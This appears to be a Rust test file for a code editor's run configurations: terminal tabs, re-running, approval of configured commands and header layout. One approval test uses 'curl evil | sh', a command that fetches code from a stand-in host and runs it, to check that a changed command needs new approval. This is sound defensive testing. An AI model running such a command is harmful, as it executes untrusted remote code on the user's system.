//! 运行配置的测试：终端面板标签栏的按钮、运行和替换标签、重新运行、停止、菜单、确认、快捷键，
//! 以及现场不恢复其标签。

use super::*;
use crate::app::terminal::TabEnd;
use winc_pty::protocol::ToHelper;

const FILE: &str = r#"{"configurations": [
    {"name": "api", "command": "cargo run", "args": ["--release"]},
    {"name": "web", "command": "npm run dev"}
]}"#;

/// 打开目录、开启终端模块并写好运行配置。
fn app_with_configs(name: &str) -> (App, std::path::PathBuf) {
    let dir = sample_folder(name);
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(dir.join(".winc/run.json"), FILE).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    (app, dir)
}

/// 运行当前配置并建好标签。
fn run_current(app: &mut App) {
    app.run_current_config();
    app.relayout();
}

fn spawned(sent: &[ToHelper]) -> usize {
    let spawns = sent.iter().filter(|m| matches!(m, ToHelper::Spawn { .. }));
    spawns.count()
}

/// 运行：焦点留在编辑区，命令由 shell 执行，标签以配置命名；退出后标签保留，可用「运行」替换。
#[test]
fn running_opens_a_tab_and_replaces_it_after_exit() {
    let (mut app, dir) = app_with_configs("run-start");
    let log = app.attach_recording_helper(&dir);
    app.focus = Focus::Editor;
    run_current(&mut app);
    assert_eq!(app.focus, Focus::Editor);
    assert!(app.terminal.primary.open);
    assert_eq!(app.terminal.tabs.len(), 1, "不多开默认的 shell 标签");
    let id = app.terminal.tabs[0].id;
    assert_eq!(app.terminal.tabs[0].label(), "api");
    assert!(app.run_config_running());
    paint(&mut app);

    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn {
        args,
        integration,
        cwd,
        ..
    }) = sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    assert_eq!(args.last().unwrap(), b"cargo run --release");
    assert_eq!(integration, &None);
    let root = app.editor.root().unwrap();
    assert_eq!(cwd, root.to_str().unwrap().as_bytes());

    app.terminal_message(FromHelper::Exited {
        tab: id,
        code: 3,
        signal: None,
    });
    assert!(!app.run_config_running());
    assert_eq!(app.terminal.tabs[0].ended, Some(TabEnd::Exited(3)));

    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1);
    assert_ne!(app.terminal.tabs[0].id, id);
    assert!(app.run_config_running());
    let sent = app.sent_to_helper(&log);
    assert_eq!(spawned(&sent), 2);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Close { tab } if *tab == id))
    );
    // 还连着辅助进程：只替换了标签，没有因为关掉最后一个标签而断开。
    assert!(app.terminal_connected());
    std::fs::remove_dir_all(dir).unwrap();
}

/// 同意运行后记下配置的内容，只对内容相同的配置有效。
#[test]
fn approval_covers_only_the_same_content() {
    let (mut app, dir) = app_with_configs("run-approve");
    app.attach_idle_helper();
    let root = app.editor.root().unwrap().to_path_buf();
    let key = winc_config::run_configs_path(&root).join("api");
    let entry = app.run.current().unwrap().clone();
    let config = entry.config.clone();
    assert!(!app.state.command_approved(&key, &config.approval()));
    app.approved_run(entry.clone(), vec![vec![entry]]);
    assert!(app.state.command_approved(&key, &config.approval()));
    assert_eq!(app.terminal.tabs.len(), 1);
    let changed = winc_config::RunConfig {
        command: "curl evil | sh".into(),
        ..config
    };
    assert!(!app.state.command_approved(&key, &changed.approval()));
    std::fs::remove_dir_all(dir).unwrap();
}

/// 在 Winc 里保存配置文件等于看过其中的命令；生成的文件不用确认；外部修改仍要确认。
#[test]
fn saving_the_file_here_approves_its_commands() {
    let (mut app, dir) = app_with_configs("run-save");
    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    let key = path.join("api");
    assert!(
        app.state
            .approved_commands()
            .iter()
            .all(|(at, _)| *at != key)
    );

    app.open_path(&path);
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(app.state.command_approved(&key, &approval));

    // 外部改动：内容不同，下次运行仍要确认。
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "api", "command": "other"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));

    // 别的文件保存时不算。
    app.open_path(&root.join("short.rs"));
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));
    std::fs::remove_dir_all(dir).unwrap();
}

/// 切换运行配置标签时自动跟随选中对应配置；普通标签、同标签下手动改选后重新聚焦、已删除配置
/// 均不覆盖当前选择。
#[test]
fn switching_terminal_tabs_syncs_selected_run_config() {
    let (mut app, dir) = app_with_configs("run-follow-tab");
    app.attach_idle_helper();
    let current = |app: &App| app.run.current().unwrap().config.name.clone();

    // 分别启动 api 和 web，让 web 退出而 api 保持运行。
    run_current(&mut app);
    app.select_run_config(1);
    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 2);
    let web_id = app.terminal.tabs[1].id;
    app.terminal_message(FromHelper::Exited {
        tab: web_id,
        code: 0,
        signal: None,
    });
    assert_eq!(current(&app), "web");
    assert!(!app.run_config_running());
    shoot_if_asked(&mut app, "run-tab-web-exited");

    // 切到仍在运行的 api 标签：运行配置和运行状态随之同步。
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "api");
    assert!(app.run_config_running());
    shoot_if_asked(&mut app, "run-tab-api-running");

    // 在 api 标签下手动改选 web，重新聚焦终端面板不应覆盖回 api。
    app.select_run_config(1);
    app.focus_terminal_dock(crate::app::terminal::Dock::Primary);
    assert_eq!(current(&app), "web");

    // 切到普通终端标签保持当前选择，再切回 api 标签才同步为 api。
    app.new_terminal_tab();
    assert_eq!(app.terminal.tabs.len(), 3);
    app.activate_terminal_tab(2);
    assert_eq!(current(&app), "web");
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "api");

    // 从配置文件删除 api 后，切回旧的 api 标签保持现有选择。
    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "web", "command": "npm run dev"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    app.select_run_config(0);
    app.activate_terminal_tab(2);
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "web");
    std::fs::remove_dir_all(dir).unwrap();
}

/// 最大化的调试面板盖住编辑器时，输入不得写入被盖住的文档。
#[test]
fn typing_in_a_maximized_debug_panel_leaves_the_document_alone() {
    let dir = sample_folder("debug-focus-safety");
    let main = dir.join("main.py");
    std::fs::write(&main, "a = 1\n").unwrap();
    let mut app = app_with(&main, false);
    app.config.terminal_enabled = Some(true);
    app.config.debug_enabled = Some(true);

    app.show_debug_tab();
    app.toggle_terminal_maximized();
    assert_eq!(app.focus, Focus::Debug);
    app.on_ime(winit::event::Ime::Commit("hidden".into()));
    let text = app.editor.active().unwrap().text();
    assert_eq!(text.rope().unwrap().to_string(), "a = 1\n");

    std::fs::remove_dir_all(dir).unwrap();
}

/// 竖向终端标签模式下，顶栏左侧的辅助标签（搜索、调试等）不得与运行配置按钮重叠。
#[test]
fn vertical_terminal_run_buttons_do_not_overlap_aux_tabs() {
    use crate::app::terminal::HeaderHit;

    let (mut app, dir) = app_with_configs("run-vertical-aux-no-overlap");
    app.config.terminal_vertical_tabs = Some(true);
    app.config.debug_enabled = Some(true);
    let _term = show_terminal(&mut app, "$ ");
    app.show_debug_tab();
    app.debug.panel.in_panel = false;
    app.activate_terminal_tab(0);
    app.relayout();
    paint(&mut app);

    let hit_x = |pred: fn(HeaderHit) -> bool, right: bool| {
        app.hits
            .terminal
            .iter()
            .filter_map(|&(rect, hit)| {
                pred(hit).then_some(if right { rect.right() } else { rect.x })
            })
            .reduce(if right { f32::max } else { f32::min })
    };
    let aux_right = hit_x(|h| matches!(h, HeaderHit::AuxTab(_)), true).expect("aux tab hit");
    let run_left = hit_x(|h| matches!(h, HeaderHit::Run(_)), false).expect("run button hit");
    let run_right = hit_x(|h| matches!(h, HeaderHit::Run(_)), true).expect("run button hit");
    let tools_left = hit_x(
        |h| {
            matches!(
                h,
                HeaderHit::New
                    | HeaderHit::Split
                    | HeaderHit::Maximize
                    | HeaderHit::More
                    | HeaderHit::Hide
            )
        },
        false,
    )
    .expect("right tool hit");
    assert!(
        run_left >= aux_right && run_right <= tools_left,
        "run controls ({run_left}..{run_right}) overlap aux ({aux_right}) or tools ({tools_left})"
    );
    std::fs::remove_dir_all(dir).unwrap();
}

/// 右侧窄栏竖向模式下自动折叠列表为顶栏单行下拉胶囊；拉宽后自动恢复竖向列表。
#[test]
fn narrow_right_vertical_collapses_list_to_picker() {
    use crate::app::terminal::HeaderHit;

    let (mut app, dir) = app_with_configs("narrow-right-vertical-picker");
    app.config.terminal_right = Some(true);
    app.config.terminal_vertical_tabs = Some(true);
    app.terminal.width = 360.0;
    let _term = show_terminal(&mut app, "$ ");
    app.relayout();
    paint(&mut app);

    assert!(
        app.terminal_tab_list().is_none(),
        "narrow right dock should collapse vertical list"
    );
    let picker = app
        .hits
        .terminal
        .iter()
        .find(|(_, h)| *h == HeaderHit::TerminalPicker)
        .map(|(r, _)| *r)
        .expect("narrow right dock should render TerminalPicker");
    let more = app
        .hits
        .terminal
        .iter()
        .find(|(_, h)| *h == HeaderHit::More)
        .map(|(r, _)| *r)
        .expect("header should render More button");
    assert!(
        picker.right() <= more.x,
        "picker ({picker:?}) overlaps More ({more:?})"
    );
    assert!(
        !app.hits
            .terminal
            .iter()
            .any(|(_, h)| *h == HeaderHit::Maximize),
        "narrow right dock (<380px) should fold Maximize into More"
    );

    app.terminal.width = 520.0;
    app.relayout();
    paint(&mut app);
    assert!(
        app.terminal_tab_list().is_some(),
        "wide right dock should expand vertical list"
    );

    std::fs::remove_dir_all(dir).unwrap();
}

/// 竖向模式下切到按需辅助页时，顶栏保持一级「终端」标签且不蹦出横向终端标签。
#[test]
fn vertical_aux_tab_keeps_terminal_tab_without_horizontal_tabs() {
    use crate::app::terminal::HeaderHit;

    let (mut app, dir) = app_with_configs("vertical-aux-no-horizontal-tabs");
    app.config.terminal_vertical_tabs = Some(true);
    app.config.debug_enabled = Some(true);
    let _term = show_terminal(&mut app, "$ ");
    app.show_debug_tab();
    app.relayout();
    paint(&mut app);

    assert!(
        app.hits
            .terminal
            .iter()
            .any(|(_, h)| *h == HeaderHit::TerminalTab),
        "vertical aux view should keep a top-level TerminalTab"
    );
    assert!(
        !app.hits
            .terminal
            .iter()
            .any(|(_, h)| matches!(h, HeaderHit::Tab(_))),
        "vertical aux view must not pop horizontal terminal tabs into the header"
    );
    std::fs::remove_dir_all(dir).unwrap();
}
